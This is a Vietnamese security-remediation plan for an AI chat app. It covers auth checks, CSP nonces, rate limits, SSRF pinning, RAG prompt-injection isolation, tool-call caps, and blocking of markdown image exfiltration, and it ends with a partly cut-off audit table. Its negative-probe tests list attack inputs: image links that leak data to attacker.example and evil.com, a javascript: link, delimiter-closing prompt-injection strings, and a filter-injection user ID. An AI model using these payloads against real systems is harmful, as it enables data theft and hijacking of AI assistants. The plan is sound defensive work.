- [ ] 2. Tạo `src/lib/utils/promptSanitization.ts` + `src/lib/utils/promptSanitization.test.ts` cài đặt `stripControlChars`, `escapeXmlText`, `escapeXmlAttribute`, `neutralizeClosingXmlTag`.
- [ ] 3. Tạo `src/lib/config/csp.ts` + `src/lib/config/csp.test.ts` cài đặt `generateCspNonce`, `buildPageCspHeader`, `API_CSP_HEADER`.

#### Pha 2 — Khắc phục Mảng 1 (`D1-F01`, `D1-F03`, `D1-F04`, `D1-F05`, `D1-F06`, `D1-F07`)

- [ ] 4. (`D1-F05`) Cập nhật `src/lib/core/encryption.ts` (khóa `decryptEncryptedText()` chỉ nhận `isGcmEncryptedText`) và chuyển 4 module `byokVault.server.ts`, `codexEncryption.server.ts`, `promptStudioPersistence.server.ts`, `trashPersistence.server.ts` sang `decryptEncryptedText(parseEncryptedText(...))`; cập nhật 5 tệp test co-located tương ứng.
- [ ] 5. (`D1-F07`) Thay `.or()` trong `src/lib/features/gems/gems.ts` bằng 2 truy vấn `.eq()` song song + cập nhật `gems.test.ts` (`Loại C`); export `fetchPinnedHttpsGet()` trong `src/lib/core/ssrfGuard.server.ts`, chuyển `src/lib/features/chat/googleDocsResolver.server.ts` sang `resolveSafeUrl` + `fetchPinnedHttpsGet`, cập nhật `ssrfGuard.server.test.ts` và `googleDocsResolver.server.test.ts` (`Loại C`).
- [ ] 6. (`D1-F06`) Cập nhật `src/lib/features/auth/auth.ts` dùng `resolveTrustHost()`, bổ sung `AUTH_TRUST_HOST` (chuỗi tùy chọn không làm sập cold-start) vào `src/lib/utils/envValidation.ts`, và thêm unit tests vào `src/lib/features/auth/auth.test.ts` và `src/lib/utils/envValidation.test.ts`.
- [ ] 7. (`D1-F01` + UX guard) Cập nhật `src/app/api/conversations/auth.ts` ủy quyền `requireApprovedUser()`, tạo `src/app/api/conversations/auth.test.ts`, cập nhật `src/app/features/chat/hooks/useConversation.ts` + `useConversation.test.ts` + `src/app/features/chat/components/ChatApp.tsx`.
- [ ] 8. (`D1-F01`, `D1-F03`, `D1-F04`) Cập nhật xác thực `requireApprovedUser()`, gắn `consumeRateLimit()` với khóa tách riêng theo đúng bảng Mục 6.3, và gắn `readBoundedJsonBody()` trên các route: `conversations/route.ts`, `conversations/[id]/branch/route.ts`, `files/route.ts`, `files/[id]/url/route.ts`, `files/upload/route.ts`, `messages/[id]/route.ts`, `messages/[id]/favorite/route.ts`, `messages/[id]/tag/route.ts`, `gallery/route.ts`, `gallery/[id]/route.ts`, `image-studio/svg/[messageId]/route.ts`, `projects/route.ts`, `local-llm/health/route.ts`, `admin/stats/route.ts`, `admin/audit-log/route.ts`; đồng bộ toàn bộ 15 tệp route test (gồm tạo mới `favorite/route.test.ts` và `tag/route.test.ts`).
- [ ] 9. (`D1-F04` cho chat-stream) Export `getMaxChatStreamPayloadSize()` trong `src/app/api/chat-stream/chatStreamHelpers.ts` + bổ sung test biên (`default`/`custom`/`invalid`/`>10MB`) trong `src/app/api/chat-stream/chatStreamHelpers.test.ts`, tái sử dụng ở `src/app/api/chat-stream/route.ts`, và thay `req.json()` bằng `readBoundedJsonBody()` trong `src/app/api/chat-stream/chatStreamCore.ts`.

#### Pha 3 — Khắc phục Mảng 2 (`D2-F01..D2-F10`)

- [ ] 10. (`D2-F06` Database Migration) Tạo `supabase/migrations/20261230133000_rag_rpc_user_ownership.sql`; áp dụng tự động lên remote Supabase (`npx supabase migration list --remote`, `npx supabase db push --remote --dry-run`, `npx supabase db push --remote --yes` hoặc fallback `db query --remote --yes -f ...` + `migration repair --status applied 20261230133000 --remote --yes`); xác minh `pg_proc` read-only (`prosecdef = true`, `proconfig` chứa `search_path`, không còn overload cũ); chạy `npm run db:types`; cập nhật `knowledge.server.ts`, `knowledge.server.test.ts` (`Loại C`), `scripts/verify-rls-negative-probe.ts`, `docs/database-schema.md`, `docs/security.md`.
- [ ] 11. (`D2-F01`, `D2-F10`) Cập nhật `src/lib/features/projects/ragContext.server.ts` (`formatKnowledgeChunks()` escape cả `<<<KNOWLEDGE_BASE_DATA_(?:START|END)>>>`, marker cũ `[KNOWLEDGE BASE CONTEXT]`/`[END KNOWLEDGE BASE CONTEXT]` và thẻ XML trong `filename`/`content`; thêm `RAG_UNTRUSTED_DATA_GUARD`, `RAG_EMPTY_HIT_NOTICE`, `applyRAGContext`) và wire vào `src/app/api/chat-stream/chatStreamCore.ts` theo đúng thứ tự Mục 6.6: `buildSystemPrompt` luôn trả `ragContext` (kể cả khi `ragEnabled && sources.length === 0`) -> tính `baseSysPromptForGemMeta` & `sysPromptWithCharts` -> gọi `applyRAGContext()` -> trừ `estimateTokens(ragContext.contextChunks)` khỏi ngân sách cloud và truyền `ragApplied` vào `computeStrataDocsTokenBudget()` -> gọi `resolveGoogleWorkspaceLinks()`; cập nhật `ragContext.server.test.ts` (`Loại C`) và `chatStreamCore.test.ts` (`Loại C`, thêm assert `gemMeta.hasSystemInstruction === false` khi không có GEM & assert `remainingTokens` đã trừ RAG).
- [ ] 12. (`D2-F04`, `D2-F05`, `D2-F07`) Áp dụng `promptSanitization` vào `ragReranker.server.ts`, `attachmentProcessor.ts`, `systemPromptBudget.ts`, `novelcrafter/promptBuilder.ts`, `personas/prompt-builder.ts`; bổ sung Negative Probe tests vào cả 5 tệp test co-located.
- [ ] 13. (`D2-F02`, `D2-F08`) Export `MAX_TOOL_CALLS_PER_ROUND = 8` trong `src/app/api/chat-stream/tools/chatToolTypes.ts`; khóa `web_fetch_20250910` trong `anthropic-stream.ts` theo `enableWebSearch && WEB_SEARCH_AVAILABLE`; áp dụng trần `MAX_TOOL_CALLS_PER_ROUND` an toàn giao thức trên cả 4 file `gemini-stream.ts`, `anthropic-stream.ts`, `openuncensored-stream.ts`, `venice-stream.ts` và bổ sung tests trên cả 4 file `*.test.ts`.
- [ ] 14. (`D2-F03`, `D2-F09`) Thêm `isAllowedMarkdownImageUrl()` vào `src/lib/utils/xssProtection.ts` + tests (`xssProtection.test.ts`, `xssProtection.property.test.ts`); thêm cặp khóa song ngữ `markdownExternalImageBlocked` và `markdownOpenExternalImage` vào `vi.ts` và `en.ts`; tạo `src/app/components/SafeMarkdownImage.tsx` + `SafeMarkdownImage.test.tsx`; wire vào `BubbleMarkdown.tsx` (`img` + `a` bọc `sanitizeUrl`) và `WorkshopMessageMarkdown.tsx` (`img` + `a` bọc `sanitizeUrl`); cập nhật `BubbleMarkdown.test.tsx` và tạo `WorkshopMessageMarkdown.test.tsx`.

#### Pha 4 — Triển khai CSP Nonce (`D1-F02`, `D1-F06`) & Verification Gate

- [ ] 15. (`D1-F02`, `D1-F06`) Tạo `src/proxy.ts` + `src/proxy.test.ts`; cập nhật `next.config.ts` (`poweredByHeader: false`, tách CSP sang `/api/:path*`, tinh gọn `images.remotePatterns`), `src/app/layout.tsx` (`async` + `await headers()` + `nonce`), `src/app/features/layout/providers.tsx` (`nonce` -> `ThemeProvider`), và cập nhật `src/lib/config/securityHeaders.test.ts` (`Loại C`).
- [ ] 16. Cập nhật `docs/CHANGELOG.md` (`< 35,000` bytes).
- [ ] 17. Chạy toàn bộ Verification Gate: `npm run verify` (`type-check`, `lint`, `test:run`, `verify-docs.mjs --strict-shorthand`, `verify-security-guards.mjs`), `npm run build`, Playwright E2E + CSP production header/hydration probe và Visual QA screenshot inspection (`1440px` & `375px` × Dark/Light) cho `SafeMarkdownImage`.

---

### 8. Test Contract & Invariants (`requires` / `ensures`)

#### Explicit Security & Functional Invariants (`requires` / `ensures`)

1. **Auth Fail-Closed Invariant (`D1-F01`)**:
   - `requires`: Mọi request vào resource API routes (`conversations*`, `files*`, `messages/[id]*`, `gallery*`, `image-studio/svg/[messageId]`, `projects`).
   - `ensures`: Phải vượt qua `requireApprovedUser()` đọc trực tiếp bảng `profiles`; tài khoản `not_whitelisted` hoặc thiếu profile nhận HTTP `403 ACCESS_PENDING`, tài khoản `is_blocked = true` nhận `403 USER_BLOCKED`, lỗi DB nhận `503 SERVICE_UNAVAILABLE`, và không gọi DB/Storage nghiệp vụ trước khi xác thực đạt.
2. **Strict CSP & Hydration Invariant (`D1-F02`, `D1-F06`)**:
   - `requires`: Response HTTP cho mọi route trang HTML khớp `src/proxy.ts` (kể cả khi gửi kèm header `Purpose: prefetch` hoặc `Next-Router-Prefetch: 1`) và mọi route `/api/:path*`.
   - `ensures`: Trang HTML nhận đúng **1** header `Content-Security-Policy` chứa `'nonce-<base64>'`, `worker-src 'self'`, không chứa `'unsafe-inline'` trong `script-src`, không chứa wildcard `https:` trong `img-src`, hai request liên tiếp có nonce khác nhau, không có header `X-Powered-By`, và React 19 + `next-themes` + `LANGUAGE_BOOTSTRAP_SCRIPT` + `audioWorklet.addModule('/worklets/pcm16-processor.js')` hoạt động với `0` lỗi `securitypolicyviolation`.
3. **Rate Limit Ordering & Key Isolation Invariant (`D1-F03`)**:
   - `requires`: Request đã xác thực vào 18 endpoint/nhóm phương thức được bảo vệ tại Mục 6.3.
   - `ensures`: Mỗi mức ngưỡng giới hạn sử dụng một khóa Redis độc lập (không khóa oan chéo phương thức); khi `consumeRateLimit()` trả `allowed: false`, handler trả ngay HTTP `429 RATE_LIMIT_EXCEEDED` kèm header `Retry-After` mà không thực thi truy vấn DB/Storage/AI nặng phía sau.
4. **Bounded Stream Body Invariant (`D1-F04`)**:
   - `requires`: `readBoundedJsonBody(req, maxBytes)` với `maxBytes > 0`, kể cả khi thiếu header `Content-Length` (`Transfer-Encoding: chunked`), `Content-Length` âm/`NaN`, hoặc ký tự UTF-8 đa byte nằm vắt ngang ranh giới chunk.
   - `ensures`: Nếu tổng số byte đọc từ stream vượt `maxBytes`, `reader.cancel()` được gọi ngay và ném `AppError(..., 413, "PAYLOAD_TOO_LARGE")` trước khi giữ trọn payload trong RAM; toàn bộ chunk được ghép và giải mã UTF-8 đúng 1 lần; JSON sai cú pháp ném `ValidationError (400)`.
5. **Strict Authenticated Encryption Invariant (`D1-F05`)**:
   - `requires`: Đầu vào cho `decryptEncryptedText()` ở phía server (`typeof window === "undefined"`).
   - `ensures`: Chỉ giải mã chuỗi thỏa `isGcmEncryptedText()` (`24 hex : 32 hex : even hex`); mọi chuỗi AES-256-CBC 2 phần (`32 hex : hex`), plaintext, hoặc authTag bị sửa đều bị từ chối fail-closed (không rơi xuống nhánh CBC/plaintext).
6. **SSRF & PostgREST Filter Isolation Invariant (`D1-F07`)**:
   - `requires`: `getGemsForUser(userId)` và `fetchGoogleExportSafely(url, ...)`.
   - `ensures`: `getGemsForUser` không bao giờ gọi `.or(...)` nội suy chuỗi; mọi hop tải Google Docs đều kiểm tra `https:`, giải phân giải IP công khai qua `resolveSafeUrl()`, ghim trực tiếp `{ address, family }` lên socket TLS (`rejectUnauthorized: true`, `servername`, `"Accept-Encoding": "identity"`), ngắt sớm `res.destroy()` ở non-2xx, từ chối fail-closed `Content-Encoding` khác `identity`, và dọn listener `AbortSignal`.
7. **RAG Isolation & Empty-Hit Grounding Invariant (`D2-F01`, `D2-F04`, `D2-F05`, `D2-F07`, `D2-F10`)**:
   - `requires`: Bất kỳ văn bản không tin cậy nào từ KB chunks, reranker inputs, file attachments, hoặc GEM/Persona XML blocks.
   - `ensures`: Dữ liệu chunk KB không bao giờ nằm trong `systemInstruction` (chỉ đặt trong `user` context part kèm delimiter đã escape); ký tự XML/delimiter tiêm nhiễm bị vô hiệu hóa hoàn toàn; khi KB trả 0 đoạn trích (`ragEnabled && !contextChunks`), `RAG_EMPTY_HIT_NOTICE` xuất hiện trong `sysPrompt`.
8. **DB-Level Vector Ownership Invariant (`D2-F06`)**:
   - `requires`: Lời gọi `match_project_knowledge(p_project_id, p_user_id, ...)` hoặc `get_project_storage_bytes(p_project_id, p_user_id)`.
   - `ensures`: Chỉ trả dữ liệu thuộc dự án có `projects.user_id = p_user_id`; `p_user_id` rỗng hoặc sai chủ sở hữu luôn trả 0 dòng / `0` bytes; `anon`/`authenticated`/`PUBLIC` bị từ chối thực thi (`42501`).
9. **Agentic Tool & Markdown Exfiltration Invariant (`D2-F02`, `D2-F03`, `D2-F08`, `D2-F09`)**:
   - `requires`: Stream AI tạo tool call hoặc sinh Markdown chứa `![alt](url)` / `[text](url)`.
   - `ensures`: `web_fetch_20250910` không được gửi lên Anthropic khi `!enableWebSearch || !WEB_SEARCH_AVAILABLE`; tối đa `8` tool call được thực thi mỗi vòng trên cả 4 provider mà vẫn giữ đủ cặp `tool_use`/`tool_result`; URL ảnh ngoài danh sách trắng không bao giờ render thẻ `<img>` tự động tải trong DOM và mọi `<a>` đều đi qua `sanitizeUrl()`.

#### Boundary, Failure Modes & Loại C Justification

- **Chấp nhận cập nhật test có chủ đích (`Loại C` — Approved Contract Changes)**:
  1. `src/lib/config/securityHeaders.test.ts`: Hợp đồng CSP trang HTML chuyển từ `next.config.ts` `/:path*` sang `src/proxy.ts` + `src/lib/config/csp.ts` (tránh trùng 2 header CSP); `next.config.ts` chuyển sang kiểm tra `poweredByHeader === false` và `/api/:path*` CSP.
  2. `src/lib/features/gems/gems.test.ts:413-431`: Hợp đồng truy vấn đổi từ `.or(...)` sang 2 truy vấn `.eq()` song song theo `D1-F07`.
  3. `src/lib/features/chat/googleDocsResolver.server.test.ts:18,86`: Hợp đồng transport đổi từ `validateSafeUrl` + `globalThis.fetch` sang DNS-pinned `resolveSafeUrl` + `fetchPinnedHttpsGet` theo `D1-F07` (giữ nguyên 100% assertion `TC-GD-*`).
  4. `src/lib/features/projects/ragContext.server.test.ts:315-353` & `src/app/api/chat-stream/chatStreamCore.test.ts:122`: Hợp đồng đổi từ `injectRAGIntoSystemPrompt` sang `applyRAGContext` (chuyển chunk RAG sang `user` context part theo `D2-F01` và thêm grounding notice theo `D2-F10`).
  5. `src/lib/features/projects/knowledge.server.test.ts:647,667`: Hợp đồng RPC bổ sung tham số `p_user_id` theo `D2-F06`.
  6. Các route test `D1-F01`/`D1-F03` (`conversations`, `branch`, `gallery`, `gallery/[id]`, `svg/[messageId]`, `projects`, `messages/[id]`): nâng cấp mock từ raw `auth()` lên `requireApprovedUser()` + `consumeRateLimit()` (bổ sung thêm assert `403`/`429`, không làm yếu bất kỳ assert cũ nào).

---

### 9. Kế Hoạch Kiểm Thử Co-Located & Verification Plan

#### Wiring Probes (Khẳng định kết nối thật end-to-end)

- **WP-01 (`D1-F01`)**: `conversations/auth.test.ts` xác minh `requireUser()` gọi thật `requireApprovedUser()` và giữ nguyên `userId` chuẩn hóa; `ChatApp` truyền `isAuthed && !isPendingAccess` vào `useConversation`.
- **WP-02 (`D1-F02` & `D1-F06`)**: Production server build (`npm run build && next start` qua runner Playwright): `GET /` (kể cả request gắn header `Purpose: prefetch` hoặc `Next-Router-Prefetch: 1`) trả đúng 1 header `Content-Security-Policy` có `'nonce-...'`, `worker-src 'self'`, không có `'unsafe-inline'` trong `script-src`, không có `X-Powered-By`, 2 request liên tiếp sinh 2 nonce khác nhau; `GET /api/user/allowed-models` trả đúng 1 header `default-src 'none'; frame-ancestors 'none'`; React 19, `next-themes`, và nạp `audioWorklet.addModule('/worklets/pcm16-processor.js')` hoạt động sạch với `0` lỗi `securitypolicyviolation` (nếu trình duyệt chặn worklet dưới `'strict-dynamic'`, áp dụng fallback `script-src 'self' 'nonce-${nonce}'` không `'strict-dynamic'` và kiểm chứng lại).
- **WP-03 (`D1-F04`)**: `chatStreamCore.test.ts` và `projects/route.test.ts` gửi `ReadableStream` chunked (không có `Content-Length`) xác minh `readBoundedJsonBody` parse thành công khi `<= maxBytes`.
- **WP-04 (`D1-F07`)**: `googleDocsResolver.server.test.ts` xác minh `resolveSafeUrl` trả `{ address, family }` được truyền thẳng vào `fetchPinnedHttpsGet`.
- **WP-05 (`D2-F01`, `D2-F10`)**: `chatStreamCore.test.ts` xác minh khi có RAG chunk -> `contents` (last user message) nhận `<<<KNOWLEDGE_BASE_DATA_START>>>`, `sysPrompt` chỉ nhận `RAG_UNTRUSTED_DATA_GUARD` (không chứa nội dung chunk), và composite cache bị bỏ qua; khi RAG empty-hit -> `sysPrompt` chứa `RAG_EMPTY_HIT_NOTICE`.
- **WP-06 (`D2-F06`)**: Sau khi auto-apply migration lên remote Supabase, truy vấn `npx supabase db query --remote --read-only` kiểm tra `pg_proc` cho `match_project_knowledge` (5 tham số, `prosecdef = true`, `search_path = public, extensions, pg_temp`) và `get_project_storage_bytes` (2 tham số, `prosecdef = true`, `search_path = public, pg_temp`), xác nhận chữ ký cũ (4 và 1 tham số) đã bị drop, và `has_function_privilege('anon', ..., 'EXECUTE') = false`.

#### Negative Probes (Chứng minh chặn đứng tấn công)

- **NP-01 (`D1-F01`)**: User `not_whitelisted` / `is_blocked` gọi `conversations`, `branch`, `files`, `files/[id]/url`, `messages/[id]*`, `gallery`, `gallery/[id]`, `svg/[messageId]`, `projects` đều nhận HTTP `403` (`ACCESS_PENDING` / `USER_BLOCKED`) và không gọi DB/Storage nghiệp vụ.
- **NP-02 (`D1-F03`)**: Giả lập `consumeRateLimit` trả `{ allowed: false, retryAfterSeconds: 42 }` trên cả 17 endpoint -> trả HTTP `429` + header `Retry-After: 42`, không gọi service/DB phía sau.
- **NP-03 (`D1-F04`)**: Gửi `ReadableStream` chunked không có `Content-Length` vượt `maxBytes` vào `readBoundedJsonBody` / `chatStreamCore` -> gọi `reader.cancel()`, trả `413 PAYLOAD_TOO_LARGE`; gửi JSON hỏng `"{bad"` vào `POST /api/projects` và `PATCH /api/messages/[id]/tag` -> trả `400 VALIDATION_ERROR`.
- **NP-04 (`D1-F05`)**: Truyền chuỗi AES-256-CBC hợp lệ (`32 hex : hex`) vào `decryptEncryptedText()`, `byokVault`, `codexEncryption`, `promptStudioPersistence`, `trashPersistence` -> tất cả đều ném lỗi từ chối, không giải mã CBC.
- **NP-05 (`D1-F06`)**: `resolveTrustHost({ NODE_ENV: "production" }) === false`; `resolveTrustHost({ NODE_ENV: "production", AUTH_TRUST_HOST: "false" }) === false`; chỉ trả `true` khi có `AUTH_TRUST_HOST="true"`, `VERCEL="1"`, hoặc `NODE_ENV !== "production"`.
- **NP-06 (`D1-F07`)**: Truyền `userId = "a@b.com,is_premade.eq.true"` vào `getGemsForUser` -> chỉ dùng `.eq("user_id", userId)` có tham số hóa, không gọi `.or()`.
- **NP-07 (`D2-F01`, `D2-F04`, `D2-F05`, `D2-F07`)**: Tiêm payload `[END KNOWLEDGE BASE CONTEXT]`, `<<<KNOWLEDGE_BASE_DATA_END>>>`, `</chunk></candidate_chunks>`, `filename: 'x" injected="1'`, `<<<ATTACHMENT_DATA_END>>>`, `</task_instructions>`, `</style_preferences>` -> xác minh toàn bộ bị escape/vô hiệu hóa và không lọt vào `systemInstruction`.
- **NP-08 (`D2-F02`)**: `anthropic-stream.test.ts` với `enableWebSearch: false` (và `WEB_SEARCH_AVAILABLE: false`) -> mảng `tools` gửi lên `ai.beta.messages.create` không chứa `web_fetch_20250910` lẫn `web_search_20250305`.
- **NP-09 (`D2-F03`, `D2-F09`)**: Render `![leak](https://attacker.example/px?d=secret)`, `![bs](/\attacker.com/px?d=secret)`, `![svg](data:image/svg+xml;base64,...)`, `![proto](//evil.com/a.png)`, và `[click](javascript:alert(1))` trong `BubbleMarkdown` và `WorkshopMessageMarkdown` -> `0` phần tử `<img>` trỏ tới host ngoài/SVG/backslash trong DOM; ảnh `https:` ngoài chuyển thành link `rel="noopener noreferrer"` (`markdownOpenExternalImage`); URL bất hợp lệ (`javascript:`, `data:image/svg+xml`, `/\attacker.com/px`) chỉ render nhãn tĩnh không click (`markdownExternalImageBlocked`, không tạo `<a href="#">`); link `javascript:` bị neutralize sang `#`. Property test (`fast-check`) xác nhận không host bất kỳ nào ngoài whitelist hoặc đường dẫn chứa `\\` vượt qua `isAllowedMarkdownImageUrl`.
- **NP-10 (`D2-F08`)**: Giả lập 12 tool call trong 1 vòng trên cả 4 stream (`gemini`, `anthropic`, `openuncensored`, `venice`) -> `executeTool` chỉ chạy đúng `8` lần và 4 lệnh dư nhận phản hồi lỗi `TOOL_CALL_LIMIT_EXCEEDED` giữ đúng số lượng response.

#### Lệnh Verification Gate & Visual QA (PowerShell 5.1)

1. `npm run verify` (chạy tuần tự `type-check`, `lint`, `test:run`, `verify-docs.mjs --strict-shorthand`, `verify-security-guards.mjs`).
2. `npm run build` (xác minh Next.js 16 production standalone build + `src/proxy.ts` + async `RootLayout` không lỗi).
3. Playwright E2E + CSP Production Verification & Visual QA (`node scripts/visual-qa-runner.mjs --script <path>` với `stdio: "ignore"`, chụp PNG `1440×900` & `375×812` × Dark/Light cho UI link fallback `SafeMarkdownImage`, kiểm tra `0` lỗi CSP trên build production, và dùng `read_file` soi từng ảnh PNG).

---

### 10. Rủi Ro Tiềm Ẩn & Phương Án Phòng Ngừa

| Kịch bản rủi ro (Adversarial Timeline)                                                                                                                                                                                                                                                                   | Tác động                                                      | Biện pháp kiểm soát kỹ thuật (Technical Control)                                                                                                                                                                                                                                                                                                                                                                                                         |
| :------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | :------------------------------------------------------------ | :------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| **R1 — Duplicate CSP Header Intersection (`D1-F02`)**: Nếu `next.config.ts` vẫn giữ `Content-Security-Policy` ở `/:path*` song song với `src/proxy.ts`, trình duyệt giao cắt 2 chính sách làm chặn toàn bộ script có nonce và chết hydration.                                                            | Nghiêm trọng (vỡ toàn bộ UI production)                       | Xóa `Content-Security-Policy` khỏi `/:path*` trong `next.config.ts`, chỉ giữ rule không giao nhau `/api/:path*`; xác minh bằng `securityHeaders.test.ts` + production HTTP header probe đếm đúng 1 header CSP.                                                                                                                                                                                                                                           |
| **R2 — Turbopack `output: "standalone"` mất nonce trên inline bootstrap chunk hoặc `'strict-dynamic'` chặn `AudioWorklet` (`D1-F02`)**: Next.js 16 Turbopack có thể inline shared runtime chunk thiếu nonce, hoặc trình duyệt bỏ qua `'self'` trong `script-src` khi tải `/worklets/pcm16-processor.js`. | Cao (chặn hydration hoặc vỡ Live Voice trên production build) | Chạy bắt buộc production build (`npm run build && next start`) + Playwright lắng nghe `securitypolicyviolation` trên 5 route kèm kiểm thử `audioWorklet.addModule('/worklets/pcm16-processor.js')`. Nếu lỗi Turbopack chunk -> kiểm chứng `experimental.turbopackSharedRuntime: false`; nếu `'strict-dynamic'` chặn worklet -> chuyển sang `script-src 'self' 'nonce-${nonce}'` (không `'strict-dynamic'`, tuyệt đối không khôi phục `'unsafe-inline'`). |
| **R3 — Bão lỗi 403 trên màn hình `not_whitelisted` (`D1-F01`)**: Sau khi khóa `GET /api/conversations` bằng `requireApprovedUser()`, user vừa đăng nhập chưa duyệt có thể kích hoạt SWR gọi lặp 403.                                                                                                     | Trung bình (console noise, tăng tải API)                      | Truyền `useConversation(isAuthed && !isPendingAccess)` từ `ChatApp.tsx` và tắt SWR `shouldRetryOnError` với HTTP `401/403`; giữ `GET /api/user/allowed-models` trả `rank` bình thường.                                                                                                                                                                                                                                                                   |
| **R4 — Lệch cặp `tool_use`/`tool_result` khi cắt `MAX_TOOL_CALLS_PER_ROUND = 8` (`D2-F08`)**: Nếu `.slice(0, 8)` bỏ qua lời gọi dư mà không trả `tool_result`/`functionResponse` tương ứng, Gemini/Anthropic/OpenAI trả HTTP 400 ở vòng tiếp theo.                                                       | Trung bình (ngắt stream đột ngột)                             | Thực thi tối đa 8 lệnh, đồng thời phát ngay kết quả lỗi có cấu trúc `TOOL_CALL_LIMIT_EXCEEDED` cho các lệnh từ thứ 9 trở đi để giữ chặt tỷ lệ 1:1 giữa yêu cầu và phản hồi tool trên cả 4 provider.                                                                                                                                                                                                                                                      |
| **R5 — Migration `D2-F06` gặp `DbPushMissingLocalError` hoặc làm hỏng `SG-07`**: Remote DB có lịch sử migration cũ không có file local, hoặc `DROP FUNCTION` không khớp chữ ký overload cũ khiến `verify-security-guards.mjs` báo lỗi `match_project_knowledge/4`.                                       | Cao (block deploy hoặc fail CI)                               | Tuân thủ đúng quy trình fallback của `database-migration/SKILL.md` (`db query --remote --yes -f ...` + `migration repair --status applied 20261230133000 --remote --yes`), khớp đúng kiểu tham số `DROP FUNCTION` (`UUID, VECTOR, DOUBLE PRECISION, INTEGER` và `UUID`), và chạy lại `node scripts/verify-security-guards.mjs` + `pg_proc` read-only check.                                                                                              |
| **R6 — Rủi ro tương thích ảnh trong Markdown chat (`D2-F03`)**: Một số câu trả lời AI trước đây chèn ảnh từ domain ngoài sẽ không tự hiển thị trực tiếp nữa.                                                                                                                                             | Thấp (thay đổi UX có chủ đích vì bảo mật)                     | Hiển thị nút/liên kết bấm mở rõ ràng song ngữ VI/EN (`Mở ảnh ngoài` / `Open external image`) kèm `alt` và `rel="noopener noreferrer"` để người dùng vẫn chủ động xem được khi tin cậy nguồn.                                                                                                                                                                                                                                                             |
| **R7 — Vi phạm biên kiến trúc `AF-01`/`AF-06`**: Đặt `SafeMarkdownImage` trong `src/components/ui/` hoặc import `storyBibleSerializer` từ `projects/` sẽ khiến `tests/architecture/fitness.test.ts` fail.                                                                                                | Thấp (phát hiện ngay khi chạy Vitest)                         | Đặt `SafeMarkdownImage.tsx` tại `src/app/components/` và `promptSanitization.ts` tại `src/lib/utils/`; kiểm chứng bằng `npm run test:run` (bao gồm `tests/architecture/fitness.test.ts`).                                                                                                                                                                                                                                                                |

---

## Audit History

### Audit Run 1

- **Reviewer**: `@reviewer` — `[REVIEWER_MODEL: Gemini 4 Neon (High)]`
- **Chế độ**: Primary Architecture Review (Tier 2 High-Risk Gatekeeper)
- **Kết quả `verify-plan.mjs`**: `[CMD]` `node scripts/verify-plan.mjs docs/plans/active/2026-12-30-audit-remediation-d1-d2-plan.md` -> `VERIFY_PLAN: PASS (0 failures, 0 warnings)`, `CRITIC_REQUIRED yes` (30 tệp nhạy cảm).
- **Kết quả `verify-docs.mjs`**: `[CMD]` `node scripts/verify-docs.mjs --strict-shorthand` -> `PASS` (`docs/CHANGELOG.md` hiện `21,952` bytes < `35,000` bytes).
- **Kiểm tra phát hiện vòng trước**: N/A (vòng thẩm định đầu tiên).
- **Tổng hợp kết quả**: `0` `[BLOCKER]` | `6` `[MAJOR]` | `1` `[MINOR]` | `4` `RISK_DISMISSED` ➔ **Chưa đạt điều kiện phê duyệt (`Changes Requested`)**.

#### Critic Findings

|  #  | Loại             |    Mức    | file:line                                                                       | Bằng chứng                                                                                                                                                                                                                                                                                             | Lý do                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                         |
| :-: | :--------------- | :-------: | :------------------------------------------------------------------------------ | :----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | :-------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------ | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------ | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
|  1  | `DEFECT`         | `[MAJOR]` | `node_modules/next/dist/docs/app/api-reference/file-conventions/proxy.md:72-80` | `[SRC]` `proxy.md:72-80`, `next.config.ts:74-88`, `src/lib/features/voice/audioPcmCapture.ts:147`, `[URL]` W3C CSP3 `'strict-dynamic'`                                                                                                                                                                 | **D1-F02 — Thiếu `config.matcher` trong `src/proxy.ts`, lỗ hổng zero-CSP qua header prefetch & rủi ro `AudioWorklet`**: (a) Mục 6.2 chưa định nghĩa `export const config = { matcher }` cho `src/proxy.ts`; không có matcher thì Proxy chạy cả `/api/*` gây trùng 2 header CSP với `next.config.ts`. (b) Nếu sao chép điều kiện `missing` (`next-router-prefetch` / `purpose: prefetch`) từ tài liệu mẫu trong khi đã gỡ CSP khỏi `/:path*` ở `next.config.ts:74-88`, mọi request `GET /` gắn header `Purpose: prefetch` hoặc `Next-Router-Prefetch: 1` (không có `RSC: 1`) sẽ bỏ qua `src/proxy.ts` và trả full HTML **không có bất kỳ header `Content-Security-Policy` nào**. (c) `audioPcmCapture.ts:147` nạp `/worklets/pcm16-processor.js` qua `audioWorklet.addModule()`; dưới `script-src 'self' 'nonce-...' 'strict-dynamic'`, trình duyệt bỏ qua `'self'` trong `script-src` trong khi `buildPageCspHeader()` thiếu `worker-src 'self'` và `WP-02` chưa kiểm thử `audioWorklet.addModule()`. **Yêu cầu sửa**: (1) Khai báo tường minh `export const config = { matcher: ["/((?!api(?:/                                                                                                                                                                                                                                                                                                                                                                                               | $)                                                                                                                 | \_next/static                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                           | \_next/image | favicon\\.ico).\*)"] }`**không dùng`missing`prefetch**; (2) thêm`worker-src 'self'`và bổ sung origin`supabaseUrl`hợp lệ vào cả`connect-src`lẫn`img-src`; (3) mở rộng `WP-02`kiểm chứng`audioWorklet.addModule('/worklets/pcm16-processor.js')`với`0`lỗi CSP trên build production (nếu trình 